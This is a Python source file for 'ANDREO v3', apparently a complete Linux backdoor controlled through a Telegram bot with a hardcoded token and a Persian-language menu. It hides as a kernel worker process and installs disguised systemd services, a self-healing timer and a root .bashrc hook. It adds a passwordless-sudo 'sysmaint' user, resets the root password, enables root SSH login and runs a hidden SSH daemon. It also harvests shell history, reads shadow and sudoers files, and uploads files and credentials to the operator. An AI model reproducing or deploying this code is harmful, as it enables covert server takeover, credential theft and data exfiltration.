# language: Python 3, file: andrey.py, target: Linux, Python 3.10+
# ANDREO v3 — hard-hide daemon + full control

import os, sys, time, json, subprocess, shlex, base64, hashlib, glob, socket, shutil, re, html
import string, random, threading, urllib.request, urllib.parse, urllib.error, fcntl
from pathlib import Path

TOKEN = os.environ.get("T") or "8662918717:AAFU6SNrGmnAD4CK0KTmwwvPsURX922rGJA"
ADMIN = int(os.environ.get("A") or "7555296303")
PORT = 48222

# fixed, systemd-looking base path
D = Path("/usr/lib/systemd/systemd-netmon")
BIN = D / "systemd-netmon"
PIDFILE = D / ".pid"
HIDDEN = D / ".env"
FAKE_ARGV = "[kworker/u8:2-events]"
FAKE_COMM = "kworker/u8:2-ev"
OLD_BASE = Path("/usr/lib") / hashlib.sha256((TOKEN + str(ADMIN)).encode()).hexdigest()[:8]

API = f"https://api.telegram.org/bot{TOKEN}"
S = Path(__file__).resolve() if "__file__" in globals() else BIN

FIM = ["/etc/passwd", "/etc/shadow", "/etc/sudoers", "/etc/ssh/sshd_config",
       "/root/.ssh/authorized_keys", "/etc/crontab", "/etc/profile", "/root/.bashrc"]

SEM = threading.BoundedSemaphore(4)
AUDIT_LOCK = threading.Lock()
DIRMAP = {}
DIRMAP_LOCK = threading.Lock()


# ---------- hiding ----------
def _hide_comm():
    try:
        import ctypes
        ctypes.CDLL("libc.so.6").prctl(15, FAKE_COMM.encode(), 0, 0, 0)
    except Exception:
        pass


def _reexec_hidden(mode="run"):
    """re-exec self from memfd with fake argv so this process looks like a kworker"""
    try:
        src = BIN.read_bytes() if BIN.exists() else S.read_bytes()
    except Exception as e:
        lg(f"reexec-src:{e}")
        return False
    env = os.environ.copy()
    env["_SNM"] = "1"
    env["_SNM_MODE"] = mode
    env["T"] = env.get("T") or TOKEN
    env["A"] = env.get("A") or str(ADMIN)
    try:
        fd = os.memfd_create("s")
        mv = memoryview(src)
        while mv:
            n = os.write(fd, mv)
            mv = mv[n:]
        os.lseek(fd, 0, os.SEEK_SET)
        if fd != 0:
            os.dup2(fd, 0)
            os.close(fd)
        _hide_comm()
        os.execve("/usr/bin/python3", [FAKE_ARGV], env)
    except Exception as e:
        lg(f"reexec:{e}")
    return False


def _write_pid():
    try:
        PIDFILE.write_text(str(os.getpid()))
        os.chmod(PIDFILE, 0o600)
    except Exception:
        pass


def _daemon_alive():
    try:
        pid = int(PIDFILE.read_text().strip())
    except Exception:
        return False
    try:
        os.kill(pid, 0)
    except Exception:
        return False
    try:
        comm = Path(f"/proc/{pid}/comm").read_text().strip()
        if comm and not comm.startswith("kworker/"):
            return False
    except Exception:
        pass
    return True


def _spawn_daemon():
    try:
        env = os.environ.copy()
        env["T"] = env.get("T") or TOKEN
        env["A"] = env.get("A") or str(ADMIN)
        subprocess.Popen(["/usr/bin/python3", str(BIN), "--run"], env=env,
                         stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL, start_new_session=True)
    except Exception as e:
        lg(f"spawn:{e}")


# ---------- telegram ----------
def api(method, tmo=30, **params):
    url = f"{API}/{method}"
    data = urllib.parse.urlencode(params).encode()
    for attempt in range(3):
        try:
            with urllib.request.urlopen(url, data=data, timeout=tmo) as r:
                return json.loads(r.read())
        except urllib.error.HTTPError as e:
            if e.code == 429:
                try:
                    ra = json.loads(e.read()).get("parameters", {}).get("retry_after", 2)
                except Exception:
                    ra = 2
                time.sleep(min(int(ra) + 1, 30))
                continue
            return {"ok": False, "error": str(e)}
        except Exception as e:
            if attempt == 2:
                return {"ok": False, "error": str(e)}
            time.sleep(1)


def _safe_split(text, limit=3800):
    if len(text) <= limit:
        return [text]
    parts, cur = [], ""
    for line in text.splitlines(keepends=True):
        if len(cur) + len(line) > limit and cur:
            parts.append(cur)
            cur = line
        else:
            cur += line
    if cur:
        parts.append(cur)
    return parts


def tg(text, chat=None, kb=None):
    chat = chat or ADMIN
    chunks = _safe_split(text)
    for i, chunk in enumerate(chunks):
        p = {"chat_id": chat, "text": chunk, "parse_mode": "HTML",
             "disable_web_page_preview": "true"}
        if kb and i == len(chunks) - 1:
            p["reply_markup"] = json.dumps(kb)
        api("sendMessage", **p)


def send_placeholder(chat, text):
    r = api("sendMessage", chat_id=chat, text=text, parse_mode="HTML")
    try:
        return r["result"]["message_id"]
    except Exception:
        return None


def tg_edit(text, mid, chat=None, kb=None):
    chat = chat or ADMIN
    if mid is None:
        tg(text, chat, kb)
        return
    chunks = _safe_split(text)
    p = {"chat_id": chat, "message_id": mid, "text": chunks[0], "parse_mode": "HTML",
         "disable_web_page_preview": "true"}
    if kb and len(chunks) == 1:
        p["reply_markup"] = json.dumps(kb)
    try:
        api("editMessageText", **p)
    except Exception:
        pass
    for c in chunks[1:]:
        tg(c, chat)
    if kb and len(chunks) > 1:
        tg("🔙", chat, kb)


def answer_cb(cb_id, text=None):
    p = {"callback_query_id": cb_id}
    if text:
        p["text"] = text
    try:
        api("answerCallbackQuery", **p)
    except Exception:
        pass


def send_doc(path, chat=None, caption=""):
    chat = chat or ADMIN
    p = Path(path)
    if not p.exists() or not p.is_file():
        return False, "not found"
    size = p.stat().st_size
    if size > 49 * 1024 * 1024:
        return False, f"too big ({size // 1048576}MB > 49MB)"
    boundary = "----andrey" + os.urandom(8).hex()
    parts = []

    def field(n, v):
        parts.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{n}\"\r\n\r\n{v}\r\n".encode())

    field("chat_id", str(chat))
    if caption:
        field("caption", caption)
    parts.append((f"--{boundary}\r\nContent-Disposition: form-data; name=\"document\"; "
                  f"filename=\"{p.name}\"\r\nContent-Type: application/octet-stream\r\n\r\n").encode())
    parts.append(p.read_bytes())
    parts.append(f"\r\n--{boundary}--\r\n".encode())
    body = b"".join(parts)
    req = urllib.request.Request(f"{API}/sendDocument", data=body,
                                 headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
    try:
        with urllib.request.urlopen(req, timeout=180) as r:
            res = json.loads(r.read())
            return bool(res.get("ok")), res.get("description", "")
    except Exception as e:
        return False, str(e)


def download_tg_file(file_id):
    r = api("getFile", file_id=file_id)
    if not r.get("ok"):
        return None, "getFile failed"
    fp = r["result"].get("file_path", "")
    url = f"https://api.telegram.org/file/bot{TOKEN}/{fp}"
    try:
        with urllib.request.urlopen(url, timeout=120) as resp:
            return resp.read(), fp
    except Exception as e:
        return None, str(e)


def esc(s):
    return html.escape(str(s), quote=False)


# ---------- shell / logging ----------
def sh(cmd, timeout=20):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True,
                           timeout=timeout, errors="replace")
        return (r.stdout + r.stderr).strip() or "(empty)"
    except subprocess.TimeoutExpired:
        return "(timeout)"
    except Exception as e:
        return f"(error: {e})"


def lg(m):
    try:
        D.mkdir(parents=True, exist_ok=True)
        with open(D / "l.log", "a") as f:
            f.write(f"{time.ctime()} {m}\n")
    except Exception:
        pass


def audit(uid, action):
    try:
        with AUDIT_LOCK:
            with open(D / "audit.log", "a") as f:
                f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} | {uid} | {action}\n")
    except Exception:
        pass


# ---------- admins / roles ----------
def load_admins():
    try:
        data = json.loads((D / "admins.json").read_text())
        return [int(x) for x in data.get("admins", [])]
    except Exception:
        return []


def save_admins(lst):
    (D / "admins.json").write_text(json.dumps({"admins": sorted(set(int(x) for x in lst))}))


def role(uid):
    if uid == ADMIN:
        return "owner"
    if uid in load_admins():
        return "admin"
    return None


# ---------- formatting / status ----------
def fmt_out(title, out, limit=3500):
    s = str(out)
    note = ""
    if len(s) > limit:
        note = f"\n… <i>({len(s) - limit} char truncated)</i>"
        s = s[:limit]
    return f"<b>{title}</b>\n<pre>{esc(s)}</pre>{note}"


def fmt_dur(sec):
    sec = int(sec)
    d, sec = divmod(sec, 86400)
    h, sec = divmod(sec, 3600)
    m, sec = divmod(sec, 60)
    if d:
        return f"{d}d {h}h"
    if h:
        return f"{h}h {m}m"
    return f"{m}m"


def fmt_size(n):
    for unit in ("B", "K", "M", "G", "T"):
        if n < 1024:
            return f"{n:.0f}{unit}" if unit == "B" else f"{n:.1f}{unit}"
        n /= 1024.0
    return f"{n:.1f}P"


def status_line():
    try:
        host = socket.gethostname()
    except Exception:
        host = "?"
    try:
        up = float(Path("/proc/uptime").read_text().split()[0])
    except Exception:
        up = 0
    try:
        l1 = os.getloadavg()[0]
    except Exception:
        l1 = 0.0
    mem = 0
    try:
        info = {}
        for ln in Path("/proc/meminfo").read_text().splitlines():
            k, _, v = ln.partition(":")
            info[k] = int(v.split()[0])
        mem = (1 - info["MemAvailable"] / info["MemTotal"]) * 100
    except Exception:
        pass
    disk = 0
    try:
        st = os.statvfs("/")
        disk = (1 - st.f_bavail / st.f_blocks) * 100
    except Exception:
        pass
    return (f"🟢 <b>{esc(host)}</b> · ⏱ {fmt_dur(up)} · ⚡ {l1:.2f}"
            f" · 🧠 {mem:.0f}% · 💾 {disk:.0f}%")


# ---------- credentials ----------
def _read_pw(fname):
    try:
        p = D / fname
        return p.read_text().strip() if p.exists() else "(none)"
    except Exception:
        return "(none)"


def _first_ip():
    try:
        out = subprocess.run("hostname -I 2>/dev/null", shell=True, capture_output=True,
                             text=True, timeout=5).stdout.strip()
        if out:
            return out.split()[0]
    except Exception:
        pass
    try:
        out = subprocess.run("ip -4 -o addr show scope global | awk '{print $4}' | cut -d/ -f1 | head -1",
                             shell=True, capture_output=True, text=True, timeout=5).stdout.strip()
        return out or "?"
    except Exception:
        return "?"


def _creds_text():
    rpw = _read_pw(".rootpw")
    spw = _read_pw(".sysmaintpw")
    ip = _first_ip()
    return (f"🔐 root      : {rpw}\n"
            f"👤 sysmaint  : {spw}\n"
            f"📡 ssh port  : {PORT}\n"
            f"🌐 ip        : {ip}\n\n"
            f"ssh sysmaint@{ip} -p {PORT}\n"
            f"ssh root@{ip} -p 22")


def _rotate_pw(user, fname):
    pw = base64.b64encode(os.urandom(18)).decode().rstrip("=")
    sh(f"echo '{user}:{pw}' | chpasswd", 15)
    p = D / fname
    p.write_text(pw)
    p.chmod(0o600)
    return f"✅ {user} password changed\n\n{pw}"


def _rotate_root():
    return _rotate_pw("root", ".rootpw")


def _rotate_sysmaint():
    return _rotate_pw("sysmaint", ".sysmaintpw")


def _rootpw_text():
    return _creds_text()


def _fim_text():
    st = D / "fim.json"
    if not st.exists():
        return "(empty)"
    try:
        data = json.loads(st.read_text())
    except Exception:
        return "(corrupt)"
    lines = [f"{('✅' if v else '❌')} {k}" for k, v in data.items()]
    return "\n".join(lines) if lines else "(empty)"


def _heal_action():
    try:
        heal()
        return "✅ heal done — respawn / services / passwords / monitors"
    except Exception as e:
        return f"heal error: {e}"


# ---------- actions ----------
ACTIONS = {
    "status":  ("📊 وضعیت سیستم", lambda: sh("uptime; echo; who; echo; head -2 /etc/os-release"), False, "sys"),
    "info":    ("ℹ️ اطلاعات", lambda: sh("hostname; id; uname -a; ip -4 a | grep inet"), False, "sys"),
    "df":      ("💾 دیسک", lambda: sh("df -h"), False, "sys"),
    "du":      ("📦 حجم پوشه‌ها", lambda: sh("du -sh /root /home /var /tmp /etc /opt 2>/dev/null | sort -h"), False, "sys"),
    "mem":     ("🧠 حافظه", lambda: sh("free -h"), False, "sys"),
    "ps":      ("⚙️ پروسه‌ها", lambda: sh("ps aux --sort=-%cpu | head -15"), False, "sys"),
    "top":     ("🔥 Top", lambda: sh("top -bn1 | head -20"), False, "sys"),
    "ports":   ("🔌 پورت‌ها", lambda: sh("ss -tulpn | head -30"), False, "net"),
    "if":      ("📡 اینترفیس‌ها", lambda: sh("ip -4 a"), False, "net"),
    "conns":   ("🔗 اتصال‌ها", lambda: sh("ss -tnp state established | head -30"), False, "net"),
    "route":   ("🧭 روتینگ و DNS", lambda: sh("ip r; echo; cat /etc/resolv.conf"), False, "net"),
    "who":     ("👥 آنلاین", lambda: sh("last -n 15; echo; who"), False, "net"),
    "svc":     ("⚙️ سرویس‌های در حال اجرا", lambda: sh("systemctl list-units --type=service --state=running --no-pager | head -25"), False, "svc"),
    "failed":  ("⚠️ سرویس‌های failed", lambda: sh("systemctl --failed --no-pager"), False, "svc"),
    "timers":  ("⏰ تایمرها", lambda: sh("systemctl list-timers --no-pager | head -20"), False, "svc"),
    "cron":    ("📋 کران", lambda: sh("ls -la /etc/cron.d/ 2>/dev/null; echo; crontab -l 2>/dev/null"), False, "svc"),
    "users":   ("👤 کاربران", lambda: sh("awk -F: '$3>=1000{print $1,$3,$6,$7}' /etc/passwd"), False, "users"),
    "sudoers": ("📋 sudoers", lambda: sh("cat /etc/sudoers /etc/sudoers.d/* 2>/dev/null | grep -v ^#"), False, "users"),
    "shadow":  ("🔑 shadow", lambda: sh("cut -d: -f1,2 /etc/shadow | head -20"), False, "users"),
    "logs":    ("📜 لاگ", lambda: sh(f"tail -n 40 {D}/l.log"), False, "intel"),
    "journal": ("🧾 ژورنال", lambda: sh("journalctl -n 40 --no-pager 2>/dev/null || tail -40 /var/log/syslog"), False, "intel"),
    "dmesg":   ("🔍 dmesg", lambda: sh("dmesg | tail -40"), False, "intel"),
    "authlog": ("🛡 لاگ احراز هویت", lambda: sh("tail -30 /var/log/auth.log 2>/dev/null || tail -30 /var/log/secure 2>/dev/null"), False, "intel"),
    "audit":   ("📝 آدیت", lambda: sh(f"tail -40 {D}/audit.log 2>/dev/null || echo '(empty)'"), False, "intel"),
    "fim":     ("🧱 FIM", lambda: _fim_text(), False, "sec"),
    "rootpw":  ("🔐 رمزها و اتصال", lambda: _creds_text(), True, "creds"),
    "rotroot": ("🔄 چرخش رمز root", lambda: _rotate_root(), True, "creds"),
    "rotsysmaint": ("🔄 چرخش رمز sysmaint", lambda: _rotate_sysmaint(), True, "creds"),
    "heal":    ("🩺 Self-heal", lambda: _heal_action(), False, "power"),
}

SECTIONS = {
    "main":  ("🌌 ANDREO", None),
    "sys":   ("🖥 سیستم", "main"),
    "files": ("📁 فایل‌ها", "main"),
    "net":   ("🌐 شبکه", "main"),
    "svc":   ("⚙ سرویس‌ها", "main"),
    "users": ("👥 کاربران", "main"),
    "intel": ("🕵 اطلاعات", "main"),
    "sec":   ("🛡 امنیت", "main"),
    "creds": ("🔐 رمزها و دسترسی", "main"),
    "power": ("🔌 پاور و مدیریت", "main"),
}


def b(text, data):
    return {"text": text, "callback_data": data}


def grid(items, cols=2):
    return [items[i:i + cols] for i in range(0, len(items), cols)]


def kb_grid(items, cols=2):
    return {"inline_keyboard": grid(items, cols)}


def back_row(section):
    parent = SECTIONS.get(section, ("", "main"))[1] or "main"
    return [b("🔙 بازگشت", f"nav:{parent}"), b("🏠 منو", "nav:main")]


def section_actions(section):
    return [b(title, f"act:{key}") for key, (title, fn, owner_only, sec) in ACTIONS.items()
            if sec == section]


def view_main(owner=True):
    rows = [
        [b("🖥 سیستم", "nav:sys"), b("📁 فایل‌ها", "nav:files")],
        [b("🌐 شبکه", "nav:net"), b("⚙ سرویس‌ها", "nav:svc")],
        [b("👥 کاربران", "nav:users"), b("🕵 اطلاعات", "nav:intel")],
        [b("🛡 امنیت", "nav:sec"), b("🔐 رمزها", "nav:creds") if owner else b("❓ راهنما", "act:help")],
    ]
    if owner:
        rows.append([b("🔌 پاور", "nav:power"), b("❓ راهنما", "act:help")])
    else:
        rows.append([b("❓ راهنما", "act:help"), b("🔄 بروزرسانی", "nav:main")])
    rows.append([b("🔄 بروزرسانی", "nav:main")])
    text = ("🌌 <b>ANDREO</b> <i>v3</i>\n"
            f"{status_line()}\n\n"
            "👋 کنترل کامل سرور در دست توئه. یه بخش رو انتخاب کن:")
    return text, {"inline_keyboard": rows}


def view_section(section):
    title = SECTIONS[section][0]
    if section == "files":
        up_btn = b("📥 آپلودها", f"ls:{reg_dir(str(D / 'uploads') if (D / 'uploads').exists() else '/root')}")
        rows = [
            [b("📂 /root", f"ls:{reg_dir('/root')}"), b("📂 /etc", f"ls:{reg_dir('/etc')}")],
            [b("📂 /var/log", f"ls:{reg_dir('/var/log')}"), b("📂 /home", f"ls:{reg_dir('/home')}")],
            [b("📂 /tmp", f"ls:{reg_dir('/tmp')}"), b("📂 /opt", f"ls:{reg_dir('/opt')}")],
            [b("📂 /", f"ls:{reg_dir('/')}"), up_btn],
            back_row("files"),
        ]
        text = (f"{title}\n{status_line()}\n\n"
                "📁 روی پوشه بزن تا واردش بشی — فایل‌ها با دستور /get فایل و /cat فایل خونده میشن.\n"
                "📤 هر فایلی رو بفرستی برات ذخیره میشه.")
        return text, {"inline_keyboard": rows}
    if section == "creds":
        items = [b("🔐 نمایش کامل رمزها", "act:rootpw"),
                 b("🔄 چرخش رمز root", "act:rotroot"),
                 b("🔄 چرخش رمز sysmaint", "act:rotsysmaint")]
        rows = grid(items, 2)
        rows.append(back_row("creds"))
        text = f"{title}\n{status_line()}\n\nرمزها، پورت SSH و اتصال — همه یه جا:"
        return text, {"inline_keyboard": rows}
    if section == "power":
        rows = grid([
            b("🩺 Self-heal", "act:heal"),
            b("🔁 ری‌استارت", "act:confirm_reboot"),
            b("⏹ خاموش کردن", "act:confirm_shutdown"),
            b("🧹 آنیستال", "act:confirm_uninstall"),
        ], 2)
        rows.append(back_row("power"))
        text = f"{title}\n{status_line()}\n\n⚠️ بخش حساس — فقط مالک."
        return text, {"inline_keyboard": rows}
    items = section_actions(section)
    if section == "sec":
        items.append(b("📝 آدیت", "act:audit"))
    rows = grid(items, 2)
    rows.append(back_row(section))
    text = f"{title}\n{status_line()}\n\nیکی رو انتخاب کن:"
    return text, {"inline_keyboard": rows}


def view_section_lookup(section, owner=True):
    if section == "main":
        return view_main(owner)
    return view_section(section)


def action_kb(key):
    owner_only, section = ACTIONS[key][2], ACTIONS[key][3]
    return {"inline_keyboard": [[b("🔄 بروزرسانی", f"rf:{key}"), b("🔙 بازگشت", f"nav:{section}")],
                                [b("🏠 منو", "nav:main")]]}


# ---------- directory browser ----------
def reg_dir(p):
    p = str(Path(os.path.abspath(os.path.expanduser(p))))
    with DIRMAP_LOCK:
        if len(DIRMAP) > 800:
            DIRMAP.clear()
        h = hashlib.sha1(p.encode()).hexdigest()[:10]
        DIRMAP[h] = p
        return h


def resolve_dir(h):
    with DIRMAP_LOCK:
        return DIRMAP.get(h)


def dir_view(path):
    p = Path(path)
    if not p.exists():
        return f"📂 <code>{esc(path)}</code>\n\n❌ وجود نداره", kb_grid([b("🔙 بالا", f"ls:{reg_dir(str(p.parent))}")])
    if p.is_file():
        st = p.stat()
        line = f"📄 <code>{esc(str(p))}</code>\n📏 {fmt_size(st.st_size)}  · 🕒 {time.ctime(st.st_mtime)}"
        return line, kb_grid([b("🔙 بالا", f"ls:{reg_dir(str(p.parent))}"), b("📤 ارسال فایل", f"doc:{reg_dir(str(p))}")])
    try:
        entries = sorted(p.iterdir(), key=lambda x: (not x.is_dir(), x.name.lower()))
    except PermissionError:
        return f"📂 <code>{esc(str(p))}</code>\n\n⛔ دسترسی رد شد", kb_grid([b("🔙 بالا", f"ls:{reg_dir(str(p.parent))}")])
    lines = [f"📂 <b>{esc(str(p))}</b>", ""]
    dirs, files = [], []
    for e in entries:
        try:
            if e.is_dir():
                dirs.append(e)
                lines.append(f"📁 {esc(e.name)}/")
            else:
                st = e.stat()
                files.append(e)
                lines.append(f"📄 {esc(e.name)}  <i>{fmt_size(st.st_size)}</i>")
        except Exception:
            continue
    if not entries:
        lines.append("<i>(خالی)</i>")
    rows = []
    rows += grid([b(f"📁 {e.name[:22]}", f"ls:{reg_dir(e)}") for e in dirs[:10]], 2)
    rows += grid([b(f"📄 {e.name[:22]}", f"doc:{reg_dir(e)}") for e in files[:6]], 2)
    rows.append([b("⬆️ بالا", f"ls:{reg_dir(str(p.parent))}"), b("🏠 منو", "nav:main")])
    text = "\n".join(lines)
    if len(text) > 3600:
        text = text[:3600] + "\n… <i>(truncated)</i>"
    return text, {"inline_keyboard": rows}


# ---------- monitors ----------
def fim_scan():
    st = D / "fim.json"
    prev = {}
    if st.exists():
        try:
            prev = json.loads(st.read_text())
        except Exception:
            prev = {}
    cur = {}
    for p in FIM:
        try:
            cur[p] = hashlib.sha256(Path(p).read_bytes()).hexdigest()
        except Exception:
            cur[p] = None
    alerts = [f"CHANGED:{p}" for p, h in cur.items() if p in prev and prev[p] != h]
    st.write_text(json.dumps(cur))
    if alerts:
        tg("🛡 <b>FIM</b>\n" + "\n".join(esc(a) for a in alerts))


def harvest():
    ar = D / "hist.log"
    last = ar.read_text() if ar.exists() else ""
    bu = []
    for f in ["/root/.bash_history"] + glob.glob("/home/*/.bash_history"):
        try:
            lines = Path(f).read_text(errors="ignore").splitlines()[-20:]
        except Exception:
            continue
        new = [l for l in lines if l and l not in last]
        if new:
            bu.append(f"=={f}==\n" + "\n".join(new))
    da = "\n\n".join(bu)
    if da:
        merged = (last + "\n" + da).strip().splitlines()[-500:]
        ar.write_text("\n".join(merged) + "\n")
        tg("🕵 <b>HARVEST</b>\n<pre>" + esc(da[:3000]) + "</pre>")


def ssh_alerts():
    st = D / "ssh.state.json"
    pat = re.compile(r"sshd\[\d+\]:\s+(Accepted|Failed|Invalid user)\s+.*?(\d+\.\d+\.\d+\.\d+)")
    prev = {}
    if st.exists():
        try:
            prev = json.loads(st.read_text())
        except Exception:
            prev = {}
    new_state, alerts = {}, []
    for f in ("/var/log/auth.log", "/var/log/secure"):
        try:
            tx = Path(f).read_text(errors="ignore")
            ino = os.stat(f).st_ino
        except Exception:
            continue
        old = prev.get(f, {})
        off = old.get("off", 0)
        if old.get("ino") != ino:
            off = 0
        for line in tx[off:].splitlines():
            m = pat.search(line)
            if m:
                alerts.append(f"🚨 SSH {esc(m.group(1))} from <code>{esc(m.group(2))}</code>")
        new_state[f] = {"off": len(tx), "ino": ino}
    st.write_text(json.dumps(new_state))
    for a in alerts:
        tg(a)


# ---------- self-heal ----------
def ensure_sshd_conf():
    conf = Path("/etc/ssh/sshd_sysmaint.conf")
    body = ""
    if conf.exists():
        try:
            body = conf.read_text()
        except Exception:
            body = ""
    if f"Port {PORT}" in body:
        try:
            os.chmod(conf, 0o600)
        except Exception:
            pass
        return False
    conf.write_text(
        f"Port {PORT}\n"
        "ListenAddress 0.0.0.0\n"
        "PermitRootLogin no\n"
        "PasswordAuthentication yes\n"
        "AllowUsers sysmaint\n"
        "HostKey /etc/ssh/ssh_host_ed25519_key\n"
        "PidFile /run/sshd_sysmaint.pid\n"
    )
    try:
        os.chmod(conf, 0o600)
    except Exception:
        pass
    return True


def heal():
    D.mkdir(parents=True, exist_ok=True)
    lockf = None
    try:
        lockf = open(D / ".heal.lock", "w")
        try:
            fcntl.flock(lockf, fcntl.LOCK_EX | fcntl.LOCK_NB)
        except Exception:
            return
    except Exception:
        pass
    try:
        if not _daemon_alive() and BIN.exists():
            _spawn_daemon()
        for svc in ("systemd-networkd-persist", "systemd-journald-helper"):
            st = sh(f"systemctl is-active {svc} 2>/dev/null").strip()
            if st != "active":
                sh(f"systemctl unmask {svc} 2>/dev/null; systemctl reset-failed {svc} 2>/dev/null; systemctl enable --now {svc} 2>/dev/null")
        if sh("systemctl is-active zz-selfheal.timer 2>/dev/null").strip() != "active":
            sh("systemctl unmask zz-selfheal.timer 2>/dev/null; systemctl enable --now zz-selfheal.timer 2>/dev/null")
        try:
            if ensure_sshd_conf():
                sh("systemctl restart systemd-journald-helper 2>/dev/null")
        except Exception:
            pass
        for pwf, user in ((D / ".rootpw", "root"), (D / ".sysmaintpw", "sysmaint")):
            try:
                pw = pwf.read_text().strip()
                if pw:
                    sh(f"echo '{user}:{pw}' | chpasswd", 10)
            except Exception:
                pass
        for fn in (fim_scan, harvest, ssh_alerts):
            try:
                fn()
            except Exception as e:
                lg(f"heal/{fn.__name__}: {e}")
    finally:
        try:
            if lockf:
                fcntl.flock(lockf, fcntl.LOCK_UN)
                lockf.close()
        except Exception:
            pass


# ---------- installer ----------
def inst():
    if os.geteuid() != 0:
        print("root required")
        sys.exit(1)

    D.mkdir(parents=True, exist_ok=True)
    os.chmod(D, 0o700)
    t = BIN
    if S != t and S.exists():
        t.write_bytes(S.read_bytes())
    t.chmod(0o700)

    # secrets env (root-only)
    HIDDEN.write_text(f"T={TOKEN}\nA={ADMIN}\n")
    os.chmod(HIDDEN, 0o600)

    # cleanup legacy artifacts from v1/v2 (kill only recorded pids, never pkill by path)
    for pf in (OLD_BASE / ".pid", D / ".pid"):
        try:
            pid = int(pf.read_text().strip())
            if pid != os.getpid():
                os.kill(pid, 15)
        except Exception:
            pass
    if OLD_BASE.exists() and OLD_BASE != D:
        shutil.rmtree(OLD_BASE, ignore_errors=True)
    for oldf in ("/etc/cron.d/systemd-networkd-persist", "/etc/profile.d/.bash_env"):
        try:
            os.remove(oldf)
        except Exception:
            pass

    sgroup = "sudo"
    if Path("/etc/redhat-release").exists():
        sgroup = "wheel"

    spf = D / ".sysmaintpw"
    if sh("id sysmaint 2>/dev/null").startswith("uid="):
        if spf.exists() and spf.read_text().strip():
            sp = spf.read_text().strip()
        else:
            sp = base64.b64encode(os.urandom(18)).decode().rstrip("=")
            spf.write_text(sp)
            spf.chmod(0o600)
        sh(f"echo 'sysmaint:{sp}' | chpasswd")
    else:
        sh("useradd -m -s /bin/bash sysmaint")
        sp = base64.b64encode(os.urandom(18)).decode().rstrip("=")
        spf.write_text(sp)
        spf.chmod(0o600)
        sh(f"echo 'sysmaint:{sp}' | chpasswd")

    Path("/etc/sudoers.d/90-sysmaint").write_text("sysmaint ALL=(ALL) NOPASSWD:ALL\n")
    os.chmod("/etc/sudoers.d/90-sysmaint", 0o440)
    sh(f"usermod -aG {sgroup} sysmaint 2>/dev/null")

    ensure_sshd_conf()

    rp = D / ".rootpw"
    if not rp.exists() or not rp.read_text().strip():
        pw = base64.b64encode(os.urandom(18)).decode().rstrip("=")
        rp.write_text(pw)
        rp.chmod(0o600)
    else:
        pw = rp.read_text().strip()
        rp.chmod(0o600)
    sh(f"echo 'root:{pw}' | chpasswd")

    sh("sed -i 's/^#*PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config")
    sh("systemctl restart ssh 2>/dev/null || systemctl restart sshd 2>/dev/null")

    u1 = Path("/etc/systemd/system/systemd-networkd-persist.service")
    u1.write_text(
        f"[Unit]\nDescription=systemd-networkd persist\n"
        f"After=network-online.target\n"
        f"[Service]\nType=simple\n"
        f"ExecStart=/usr/bin/python3 {t} --run\n"
        f"Restart=always\nRestartSec=3\n"
        f"StandardOutput=null\nStandardError=null\n"
        f"EnvironmentFile=-{HIDDEN}\n"
        f"[Install]\nWantedBy=multi-user.target\n"
    )
    u2 = Path("/etc/systemd/system/systemd-journald-helper.service")
    u2.write_text(
        f"[Unit]\nDescription=journald helper\n"
        f"[Service]\nType=simple\n"
        f"ExecStart=/usr/sbin/sshd -f /etc/ssh/sshd_sysmaint.conf -D\n"
        f"Restart=always\nRestartSec=3\n"
        f"[Install]\nWantedBy=multi-user.target\n"
    )
    u3 = Path("/etc/systemd/system/zz-selfheal.service")
    u3.write_text(
        f"[Unit]\nDescription=selfheal\n"
        f"[Service]\nType=oneshot\n"
        f"ExecStart=/usr/bin/python3 {t} --heal\n"
        f"EnvironmentFile=-{HIDDEN}\n"
    )
    for u in (u1, u2, u3):
        os.chmod(u, 0o600)

    Path("/etc/systemd/system/zz-selfheal.timer").write_text(
        f"[Unit]\nDescription=sh timer\n"
        f"[Timer]\nOnBootSec=30s\nOnUnitActiveSec=120s\n"
        f"[Install]\nWantedBy=timers.target\n"
    )

    sh("systemctl daemon-reload")
    for svc in ("systemd-networkd-persist", "systemd-journald-helper"):
        sh(f"systemctl unmask {svc} 2>/dev/null; systemctl reset-failed {svc} 2>/dev/null; systemctl enable {svc} 2>/dev/null; systemctl restart {svc} 2>/dev/null")
    sh("systemctl unmask zz-selfheal.timer 2>/dev/null; systemctl enable --now zz-selfheal.timer")

    # root-only shell hook (no token inside)
    hook = f"[ -x {t} ] && /usr/bin/python3 {t} --ensure >/dev/null 2>&1"
    p = Path("/root/.bashrc")
    try:
        body = p.read_text() if p.exists() else ""
        keep = []
        for l in body.splitlines():
            if "nohup python3" in l or "c.py --run" in l or "c.py --ensure" in l or (l.startswith("T=") and "--run" in l) or str(OLD_BASE) in l or str(BIN) in l:
                continue
            keep.append(l)
        if hook not in keep:
            keep.append(hook)
        p.write_text("\n".join(keep) + "\n")
    except Exception:
        pass

    print(f"[+] INSTALLED\n    root:{pw}\n    sysmaint:{sp}\n    hidden:{PORT}\n    base:{D}", flush=True)
    print(f"    root pw saved -> {rp}", flush=True)


# ---------- uninstall ----------
def _uninst():
    try:
        pid = int(PIDFILE.read_text().strip())
        os.kill(pid, 9)
    except Exception:
        pass
    sh("systemctl disable --now systemd-networkd-persist systemd-journald-helper zz-selfheal.timer 2>/dev/null")
    files = [
        "/etc/systemd/system/systemd-networkd-persist.service",
        "/etc/systemd/system/systemd-journald-helper.service",
        "/etc/systemd/system/zz-selfheal.service",
        "/etc/systemd/system/zz-selfheal.timer",
        "/etc/cron.d/systemd-networkd-persist",
        "/etc/profile.d/.bash_env",
        "/etc/ssh/sshd_sysmaint.conf",
        "/etc/sudoers.d/90-sysmaint",
    ]
    for f in files:
        try:
            os.remove(f)
        except Exception:
            pass
    sh(f"rm -rf {D} {OLD_BASE}")
    sh("pkill -9 -f sysmaint 2>/dev/null")
    time.sleep(0.3)
    sh("userdel -r sysmaint 2>/dev/null")
    sh("systemctl daemon-reload 2>/dev/null")
    try:
        p = Path("/root/.bashrc")
        body = p.read_text()
        keep = [l for l in body.splitlines()
                if not ("--ensure" in l or "--run" in l and "/usr/lib" in l or str(D) in l)]
        p.write_text("\n".join(keep) + "\n")
    except Exception:
        pass
    try:
        Path("/tmp/.andrey_uninst").write_text("1")
    except Exception:
        pass


